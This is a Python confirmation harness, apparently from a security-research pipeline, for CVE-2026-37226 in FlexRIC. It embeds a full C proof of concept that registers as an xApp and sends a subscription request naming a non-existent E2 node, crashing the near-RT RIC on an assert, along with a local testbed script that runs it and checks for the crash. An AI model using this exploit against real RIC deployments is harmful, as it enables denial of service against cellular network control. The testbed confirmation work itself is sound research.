"""Confirmation harness for CVE-2026-37226: crash on non-existent E2 node.

The iApp handler for E42_RIC_SUBSCRIPTION_REQUEST (msg_handler_iapp.c:342-343)
calls `valid_global_e2_node()` with the E2 node ID from the request. If the
node doesn't exist, the function returns false and the assert fires → SIGABRT.

The PoC:
  1. Registers as a valid xApp via E42 Setup (gets real xapp_id)
  2. Sends E42_RIC_SUBSCRIPTION_REQUEST with valid xapp_id but a fabricated
     E2 node ID that doesn't match any connected E2 agent
  3. Confirms crash via CrashDetector (assert in valid_global_e2_node)

~$0 cost — no LLM calls.
"""

from __future__ import annotations

import argparse
import json
import re
import sys

from agent_pipeline.testbed.runner import (
    _wsl_run,
    _wsl_write_file,
    POC_BUILD_DIR,
    ASN_INCLUDE,
    NEAR_RIC_LIB,
)


def generate_37226_poc() -> str:
    """C PoC that registers as valid xApp then sends subscription request
    with a non-existent E2 node ID, triggering CVE-37226."""
    return """\
/* PoC: CVE-2026-37226 — Crash on non-existent E2 node in subscription request
 *
 * Registers as a valid xApp (E42 Setup), then sends an
 * E42_RIC_SUBSCRIPTION_REQUEST referencing an E2 node that
 * is NOT connected to the RIC. The iApp's assert at:
 *   assert(valid_global_e2_node(iapp, &e42_sr->id))
 * in msg_handler_iapp.c fires → SIGABRT.
 *
 * Testbed test case for defensive research on FlexRIC v2.0.0.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <errno.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "RANfunction-Item.h"
#include "E42setupRequest.h"
#include "E42setupResponse.h"
#include "E42RICsubscriptionRequest.h"
#include "XAPP-ID.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RICsubscriptionDetails.h"
#include "RICaction-ToBeSetup-Item.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36422
#define E2AP_PPID   18

static int sctp_fd = -1;

static int sctp_connect(void)
{
    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return -1; }

    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);

    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect");
        close(sctp_fd);
        return -1;
    }
    return 0;
}

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encode failed: %s\\n",
                er.failed_type ? er.failed_type->name : "?");
        return -1;
    }
    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); return -1; }
    return ret;
}

static int recv_response(uint8_t *rbuf, size_t bufsz)
{
    struct timeval tv = {5, 0};
    setsockopt(sctp_fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    return sctp_recvmsg(sctp_fd, rbuf, bufsz, NULL, NULL, &sinfo, &flags);
}

static int send_e42_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 14;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42setupRequest;

    E42setupRequest_t *req = &im->value.choice.E42setupRequest;
    E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
    ie_rf->id = 10;
    ie_rf->criticality = 0;
    ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8;
    rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

static long parse_xapp_id(const uint8_t *buf, int len)
{
    E2AP_PDU_t *pdu = NULL;
    asn_dec_rval_t rv = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&pdu, buf, len);
    if (rv.code != RC_OK || pdu == NULL) return -1;
    if (pdu->present != E2AP_PDU_PR_successfulOutcome) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    SuccessfulOutcome_t *so = pdu->choice.successfulOutcome;
    if (so->procedureCode != 14) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    E42setupResponse_t *resp = &so->value.choice.E42setupResponse;
    long xid = -1;
    for (int i = 0; i < resp->protocolIEs.list.count; i++) {
        E42setupResponseIEs_t *ie = (E42setupResponseIEs_t *)resp->protocolIEs.list.array[i];
        if (ie->id == 62) { xid = ie->value.choice.XAPP_ID; break; }
    }
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
    return xid;
}

static int send_e42_sub_request_bad_node(long xapp_id)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 15; /* E42RICsubscription */
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42RICsubscriptionRequest;

    E42RICsubscriptionRequest_t *out =
        &im->value.choice.E42RICsubscriptionRequest;

    /* IE 1: XAPP_ID (valid — our assigned ID) */
    E42RICsubscriptionRequest_IEs_t *ie_xapp = calloc(1, sizeof(*ie_xapp));
    ie_xapp->id = 62;
    ie_xapp->criticality = 0;
    ie_xapp->value.present = E42RICsubscriptionRequest_IEs__value_PR_XAPP_ID;
    ie_xapp->value.choice.XAPP_ID = xapp_id;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_xapp);

    /* IE 2: GlobalE2node-ID (NON-EXISTENT — gNB with NB_ID=99999) */
    E42RICsubscriptionRequest_IEs_t *ie_node = calloc(1, sizeof(*ie_node));
    ie_node->id = 3;
    ie_node->criticality = 0;
    ie_node->value.present = E42RICsubscriptionRequest_IEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie_node->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
    /* PLMN = 999-99 (non-existent) */
    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x99;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf9;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x99;
    /* NB_ID = 99999 (28 bits) */
    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    /* 99999 = 0x1869F → shift left 4 = 0x1869F0 → bytes 00 01 86 9F */
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = 0x01;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = 0x86;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x9F;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_node);

    /* IE 3: RICrequestID (flat, not nested) */
    E42RICsubscriptionRequest_IEs_t *ie_ric = calloc(1, sizeof(*ie_ric));
    ie_ric->id = 29;
    ie_ric->criticality = 0;
    ie_ric->value.present = E42RICsubscriptionRequest_IEs__value_PR_RICrequestID;
    ie_ric->value.choice.RICrequestID.ricRequestorID = 1;
    ie_ric->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ric);

    /* IE 4: RANfunctionID */
    E42RICsubscriptionRequest_IEs_t *ie_ran = calloc(1, sizeof(*ie_ran));
    ie_ran->id = 5;
    ie_ran->criticality = 0;
    ie_ran->value.present = E42RICsubscriptionRequest_IEs__value_PR_RANfunctionID;
    ie_ran->value.choice.RANfunctionID = 148;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ran);

    /* IE 5: RICsubscriptionDetails */
    E42RICsubscriptionRequest_IEs_t *ie_det = calloc(1, sizeof(*ie_det));
    ie_det->id = 30;
    ie_det->criticality = 0;
    ie_det->value.present = E42RICsubscriptionRequest_IEs__value_PR_RICsubscriptionDetails;

    /* Event trigger: minimal 1 byte */
    ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.buf = calloc(1, 1);
    ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.buf[0] = 0x00;
    ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.size = 1;

    /* One action item */
    RICaction_ToBeSetup_ItemIEs_t *act = calloc(1, sizeof(*act));
    act->id = 19;
    act->criticality = 0;
    act->value.present = RICaction_ToBeSetup_ItemIEs__value_PR_RICaction_ToBeSetup_Item;
    act->value.choice.RICaction_ToBeSetup_Item.ricActionID = 0;
    act->value.choice.RICaction_ToBeSetup_Item.ricActionType = 0; /* report */
    ASN_SEQUENCE_ADD(&ie_det->value.choice.RICsubscriptionDetails.ricAction_ToBeSetup_List.list, act);
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_det);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

int main(void)
{
    setbuf(stdout, NULL);
    printf("[poc] CVE-2026-37226: non-existent E2 node in subscription request\\n");

    if (sctp_connect() < 0) return 1;
    printf("[poc] Connected to iApp port %d.\\n", TARGET_PORT);

    /* Step 1: register as valid xApp */
    printf("[poc] Step 1: Sending E42 Setup Request...\\n");
    if (send_e42_setup() < 0) { close(sctp_fd); return 1; }

    usleep(2000000);
    uint8_t rbuf[8192];
    int rlen = recv_response(rbuf, sizeof(rbuf));
    if (rlen <= 0) {
        printf("[poc] No E42 Setup Response.\\n");
        close(sctp_fd);
        return 1;
    }

    long my_xapp_id = parse_xapp_id(rbuf, rlen);
    printf("[poc] Got xapp_id = %ld\\n", my_xapp_id);
    if (my_xapp_id < 0) {
        printf("[poc] Failed to parse xapp_id.\\n");
        close(sctp_fd);
        return 1;
    }

    /* Step 2: send subscription request with non-existent E2 node */
    printf("[poc] Step 2: Sending E42 RIC Subscription Request with fake E2 node (NB_ID=99999)...\\n");
    if (send_e42_sub_request_bad_node(my_xapp_id) < 0) {
        close(sctp_fd);
        return 1;
    }

    usleep(3000000);
    rlen = recv_response(rbuf, sizeof(rbuf));
    if (rlen > 0) {
        printf("[poc] Got %d bytes response (RIC still alive — vulnerability may not have triggered).\\n", rlen);
    } else {
        printf("[poc] No response (RIC likely crashed on assert in valid_global_e2_node).\\n");
    }

    close(sctp_fd);
    printf("[poc] Done.\\n");
    return 0;
}
"""


TESTBED_SCRIPT_37226 = r"""#!/bin/bash
POC_BIN="${1:?usage: $0 <poc_binary>}"
FLEXRIC_DIR="/home/jacob/src/flexric"
RIC_BIN="$FLEXRIC_DIR/build/examples/ric/nearRT-RIC"
AGENT_BIN="$FLEXRIC_DIR/build/examples/emulator/agent/emu_agent_gnb"

cd "$FLEXRIC_DIR"

for p in $(pgrep -x nearRT-RIC 2>/dev/null); do kill -9 $p 2>/dev/null; done
for p in $(pgrep -x emu_agent_gnb 2>/dev/null); do kill -9 $p 2>/dev/null; done
sleep 1

$RIC_BIN > /tmp/ric_out.log 2>&1 &
RIC_PID=$!
sleep 3
if ! kill -0 $RIC_PID 2>/dev/null; then
    echo "@@RIC_FAILED@@"
    cat /tmp/ric_out.log 2>/dev/null
    exit 1
fi
echo "@@RIC_RUNNING@@"

# Need agent so the iApp has E2 nodes (but the PoC references a DIFFERENT node)
$AGENT_BIN > /tmp/agent_out.log 2>&1 &
AGENT_PID=$!
sleep 3
echo "@@AGENT_RUNNING@@"

echo "@@POC_START@@"
timeout 30 "$POC_BIN" > /tmp/poc_out.log 2>&1
POC_RC=$?
echo "@@POC_RC=$POC_RC@@"

echo "@@POC_OUTPUT@@"
cat /tmp/poc_out.log 2>/dev/null
echo "@@POC_OUTPUT_END@@"

sleep 2

if kill -0 $RIC_PID 2>/dev/null; then
    echo "@@RIC_ALIVE@@"
    kill $RIC_PID 2>/dev/null; wait $RIC_PID 2>/dev/null
else
    wait $RIC_PID 2>/dev/null
    RIC_RC=$?
    echo "@@RIC_CRASHED@@"
    echo "@@RIC_EXIT=$RIC_RC@@"
fi

kill $AGENT_PID 2>/dev/null; wait $AGENT_PID 2>/dev/null

echo "@@RIC_LOG@@"
cat /tmp/ric_out.log 2>/dev/null | tail -50
echo "@@RIC_LOG_END@@"
echo "@@DONE@@"
"""


def compile_37226_poc() -> tuple[bool, str, str]:
    poc_name = "poc_37226_bad_node"
    wsl_src = f"{POC_BUILD_DIR}/{poc_name}.c"
    wsl_obj = f"{POC_BUILD_DIR}/{poc_name}.o"
    wsl_bin = f"{POC_BUILD_DIR}/{poc_name}"

    _wsl_run(f"mkdir -p {POC_BUILD_DIR}", timeout=5)
    _wsl_write_file(wsl_src, generate_37226_poc())

    r1 = _wsl_run(
        f"gcc-10 -g -O0 -c -I{ASN_INCLUDE} {wsl_src} -o {wsl_obj} 2>&1",
        timeout=30,
    )
    if r1.returncode != 0:
        return False, "", f"Compile: {r1.stdout}{r1.stderr}"

    r2 = _wsl_run(
        f"gcc-10 -g -O0 {wsl_obj} {NEAR_RIC_LIB} -lsctp -lpthread -ldl -lm -o {wsl_bin} 2>&1",
        timeout=30,
    )
    if r2.returncode != 0:
        return False, "", f"Link: {r2.stdout}{r2.stderr}"

    return True, wsl_bin, ""


def run_37226_confirmation() -> dict:
    result = {
        "cve": "CVE-2026-37226",
        "type": "crash_nonexistent_e2_node",
        "target_site": "msg_handler_iapp.c:343 — assert(valid_global_e2_node(...))",
    }

    print("[*] Compiling CVE-37226 PoC...")
    ok, poc_bin, err = compile_37226_poc()
    if not ok:
        result["confirmed"] = False
        result["error"] = err
        print(f"[!] Compile failed: {err}")
        return result
    print(f"[+] Compiled: {poc_bin}")

    script_path = "/tmp/flexric_37226_runner.sh"
    _wsl_write_file(script_path, TESTBED_SCRIPT_37226)
    _wsl_run(f"chmod +x {script_path}", timeout=5)

    print("[*] Running CVE-37226 PoC against testbed...")
    r = _wsl_run(f"bash {script_path} {poc_bin}", timeout=90)
    output = r.stdout + r.stderr

    result["ric_started"] = "@@RIC_RUNNING@@" in output
    result["ric_crashed"] = "@@RIC_CRASHED@@" in output
    result["ric_alive"] = "@@RIC_ALIVE@@" in output

    m = re.search(r"@@RIC_EXIT=(\d+)@@", output)
    if m:
        result["ric_exit_code"] = int(m.group(1))

    m = re.search(r"@@POC_OUTPUT@@\n?(.*?)@@POC_OUTPUT_END@@", output, re.DOTALL)
    if m:
        result["poc_output"] = m.group(1).strip()

    m = re.search(r"@@RIC_LOG@@\n?(.*?)@@RIC_LOG_END@@", output, re.DOTALL)
    if m:
        result["ric_log_tail"] = m.group(1).strip()

    # Check for crash with assert
    ric_log = result.get("ric_log_tail", "")
    crash_site = ""
    for pattern in [
        r"([\w_]+\.c):(\d+).*assert",
        r"Assertion.*failed.*([\w_]+\.c):(\d+)",
        r"([\w_]+\.c):(\d+):.*Assertion",
    ]:
        m2 = re.search(pattern, ric_log, re.IGNORECASE)
        if m2:
            crash_site = f"{m2.group(1)}:{m2.group(2)}"
            break

    if result["ric_crashed"] and crash_site:
        result["confirmed"] = True
        result["crash_site"] = crash_site
        result["evidence"] = (
            f"RIC crashed (SIGABRT) at {crash_site} when xApp sent "
            f"E42_RIC_SUBSCRIPTION_REQUEST with non-existent E2 node ID."
        )
    elif result["ric_crashed"]:
        result["confirmed"] = True
        result["crash_site"] = "unknown (assert, see ric_log)"
        result["evidence"] = (
            "RIC crashed when xApp sent subscription request with "
            "non-existent E2 node ID. Crash site not extracted from log."
        )
    else:
        result["confirmed"] = False
        result["note"] = "RIC did not crash — vulnerability may not have triggered."

    return result


def main():
    parser = argparse.ArgumentParser(description="CVE-2026-37226 confirmation")
    parser.add_argument("--output", "-o", type=str, default=None)
    args = parser.parse_args()

    result = run_37226_confirmation()

    output_json = json.dumps(result, indent=2)
    if args.output:
        with open(args.output, "w") as f:
            f.write(output_json)
        print(f"[*] Results written to {args.output}")
    else:
        print(output_json)

    if result.get("confirmed"):
        print(f"\n[+] CVE-2026-37226 CONFIRMED: crash at {result.get('crash_site','?')}")
    else:
        print(f"\n[-] NOT CONFIRMED: {result.get('note', result.get('error', 'unknown'))}")

    return 0 if result.get("confirmed") else 1


if __name__ == "__main__":
    sys.exit(main())
